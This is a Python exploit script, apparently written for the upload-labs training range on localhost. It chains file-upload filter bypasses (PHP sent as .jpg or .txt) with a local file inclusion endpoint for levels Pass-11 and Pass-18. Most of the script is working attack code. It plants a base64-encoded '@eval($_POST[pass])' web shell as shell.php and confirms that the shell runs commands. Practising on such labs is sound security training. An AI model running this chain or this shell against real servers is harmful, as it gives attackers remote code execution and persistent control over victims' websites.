# -*- coding: utf-8 -*-
"""
Upload Auto Fuzz - Pass-11/18 文件包含链式利用
通过 /include.php 包含执行上传的文件
"""

import requests
import re
import sys
import os
import time
import base64

requests.packages.urllib3.disable_warnings()

BASE = 'http://localhost:4567'
INCLUDE_URL = f'{BASE}/include.php'


def clean_uploads():
    for _ in range(3):
        r = requests.get(f'{BASE}/rmdir.php?action=clean_upload_file', verify=False)
        m = re.search(r'删除成功：(\d+)', r.content.decode('utf-8'))
        if m and int(m.group(1)) == 0:
            break
        time.sleep(0.1)


def get_uploaded_path(body):
    for m in re.finditer(r'<img[^>]+src\s*=\s*["\']([^"\']+)["\']', body, re.IGNORECASE):
        val = m.group(1)
        if re.search(r'\d{10,}', val) and not val.startswith('/img/') and not val.startswith('/js/') and not val.startswith('/css/'):
            return val

    # fallback
    m = re.search(r'\.\./(upload[^ "\'<>]+)', body)
    return m.group(0) if m else None


def include_file(filepath):
    basename = filepath.split('/')[-1] if '/' in filepath else filepath

    if filepath.startswith('../upload/'):
        paths = [f'upload/{basename}', f'./upload/{basename}']
    else:
        paths = [basename, f'./{basename}']

    seen = set()
    for p in paths:
        if p not in seen:
            seen.add(p)
            try:
                r = requests.get(f'{INCLUDE_URL}?file={p}', verify=False, timeout=3)
                if 'INCLUDE_OK' in r.text or 'HELLO' in r.text or 'DONE' in r.text:
                    return True, p
            except:
                pass
    return False, None


def verify_shell():
    for sp in [f'{BASE}/shell.php', f'{BASE}/upload/shell.php']:
        try:
            r = requests.post(sp, data={'pass': 'echo "SHELL_OK";'}, verify=False, timeout=3)
            if 'SHELL_OK' in r.text:
                return True, sp
        except:
            pass
    return False, None


def pass11_bypass():
    print('\n=== Pass-11 ===')
    clean_uploads()

    url = f'{BASE}/Pass-11/index.php?save_path=../upload'
    r = requests.post(url, files={'upload_file': ('test.jpg', b'<?php echo "INCLUDE_OK"; ?>', 'image/jpeg')}, data={'submit': 'upload'}, verify=False)
    path = get_uploaded_path(r.content.decode('utf-8', errors='replace'))
    print(f'  Upload: {path}')

    if path:
        ok, ip = include_file(path)
        if ok:
            print(f'  [OK] Include: {ip}')

            # Create shell.php
            clean_uploads()
            shell_b64 = base64.b64encode(b'<?php @eval($_POST[pass]); ?>').decode()
            payload = f'<?php file_put_contents("shell.php", base64_decode("{shell_b64}")); echo "DONE"; ?>'.encode()
            url2 = f'{BASE}/Pass-11/index.php?save_path=../upload'
            r2 = requests.post(url2, files={'upload_file': ('shell.jpg', payload, 'image/jpeg')}, data={'submit': 'upload'}, verify=False)
            path2 = get_uploaded_path(r2.content.decode('utf-8', errors='replace'))
            if path2:
                ok2, ip2 = include_file(path2)
                if ok2:
                    ok_shell, shell_path = verify_shell()
                    if ok_shell:
                        print(f'  [OK] shell at: {shell_path} (password: pass)')
                        return True
    return False


def pass18_bypass():
    print('\n=== Pass-18 ===')
    clean_uploads()

    url = f'{BASE}/Pass-18/index.php'
    r = requests.post(url, files={'upload_file': ('cmd.txt', b'<?php echo "INCLUDE_OK"; ?>', 'text/plain')}, data={'submit': 'upload'}, verify=False)
    path = get_uploaded_path(r.content.decode('utf-8', errors='replace'))
    print(f'  Upload: {path}')

    if path:
        ok, ip = include_file(path)
        if ok:
            print(f'  [OK] Include: {ip}')

            # Create shell.php
            clean_uploads()
            shell_b64 = base64.b64encode(b'<?php @eval($_POST[pass]); ?>').decode()
            payload = f'<?php file_put_contents("shell.php", base64_decode("{shell_b64}")); echo "DONE"; ?>'.encode()
            r2 = requests.post(url, files={'upload_file': ('shell.txt', payload, 'text/plain')}, data={'submit': 'upload'}, verify=False)
            path2 = get_uploaded_path(r2.content.decode('utf-8', errors='replace'))
            if path2:
                ok2, ip2 = include_file(path2)
                if ok2:
                    ok_shell, shell_path = verify_shell()
                    if ok_shell:
                        print(f'  [OK] shell at: {shell_path} (password: pass)')
                        return True
    return False


def main():
    import argparse
    parser = argparse.ArgumentParser()
    parser.add_argument('--level', type=int, default=0)
    args = parser.parse_args()

    results = {}
    if args.level in [0, 11]:
        results[11] = pass11_bypass()
    if args.level in [0, 18]:
        results[18] = pass18_bypass()

    print('\n=== RESULTS ===')
    for level, ok in results.items():
        print(f'Pass-{level}: {"SUCCESS" if ok else "FAIL"}')
    return 0 if all(results.values()) else 1


if __name__ == '__main__':
    import sys
    sys.exit(main())
